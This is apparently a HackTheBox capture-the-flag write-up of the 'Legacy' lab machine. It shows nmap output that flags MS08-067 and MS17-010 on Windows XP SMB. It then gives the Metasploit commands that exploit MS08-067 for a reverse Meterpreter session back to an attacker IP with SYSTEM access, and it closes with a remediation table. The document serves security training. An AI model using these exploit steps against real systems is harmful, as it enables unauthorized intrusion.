# Legacy — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.149.148 | **Attacker IP:** 10.10.15.130

## Machine info

![Legacy machine card](images/01-machine-card.png)

## Summary

**Legacy** is a HackTheBox machine built around an unpatched Windows XP host whose SMB service is vulnerable to the MS08-067 remote code execution flaw, exploited directly through Metasploit to obtain a SYSTEM-level Meterpreter session.

**Attack chain:** MS08-067 SMB Exploitation → Meterpreter Session → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a full TCP port scan including vulnerability scripts.

```
nmap -p- -sS -sV --script=vuln -oN scan.txt 10.129.149.148

PORT    STATE SERVICE      VERSION
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Microsoft Windows XP microsoft-ds
Service Info: OSs: Windows, Windows XP; CPE: cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_xp
Host script results:
|_samba-vuln-cve-2012-1182: NT_STATUS_ACCESS_DENIED
| smb-vuln-ms08-067: 
|   VULNERABLE:
|   Microsoft Windows system vulnerable to remote code execution (MS08-067)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2008-4250
|           The Server service in Microsoft Windows 2000 SP4, XP SP2 and SP3, Server 2003 SP1 and SP2,
|           Vista Gold and SP1, Server 2008, and 7 Pre-Beta allows remote attackers to execute arbitrary
|           code via a crafted RPC request that triggers the overflow during path canonicalization.
|           
|     Disclosure date: 2008-10-23
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2008-4250
|_      https://technet.microsoft.com/en-us/library/security/ms08-067.aspx
|_smb-vuln-ms10-061: ERROR: Script execution failed (use -d to debug)
|_smb-vuln-ms10-054: false
| smb-vuln-ms17-010: 
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|           
|     Disclosure date: 2017-03-14
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
```

The open ports identified the target as a Windows XP host, with `smb-vuln-ms08-067` and `smb-vuln-ms17-010` both flagging the SMB service as vulnerable.

## 2. Remote Code Execution via MS08-067 to SYSTEM

The `ms08_067_netapi` module was selected and configured against the target:

```
msf > use exploit/windows/smb/ms08_067_netapi
msf exploit(windows/smb/ms08_067_netapi) > set rhosts 10.129.149.148
msf exploit(windows/smb/ms08_067_netapi) > set lhost 10.10.15.130
```

The exploit was launched, triggering the vulnerability and opening a Meterpreter session:

![Meterpreter session opened via MS08-067](images/02-meterpreter-session.png)

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was then obtained:

```
meterpreter > shell
Process 500 created.
Channel 1 created.
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.
C:\WINDOWS\system32>
```

Both target files were present directly on the desktops of john and Administrator.

![User target file](images/03-user-flag.png)

![Root target file](images/04-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Unpatched Windows XP SMB service vulnerable to the MS08-067 remote code execution flaw in the Server service's path canonicalization, allowing unauthenticated remote code execution as SYSTEM | Apply the MS08-067 security update and keep the OS on a current, supported patch level |
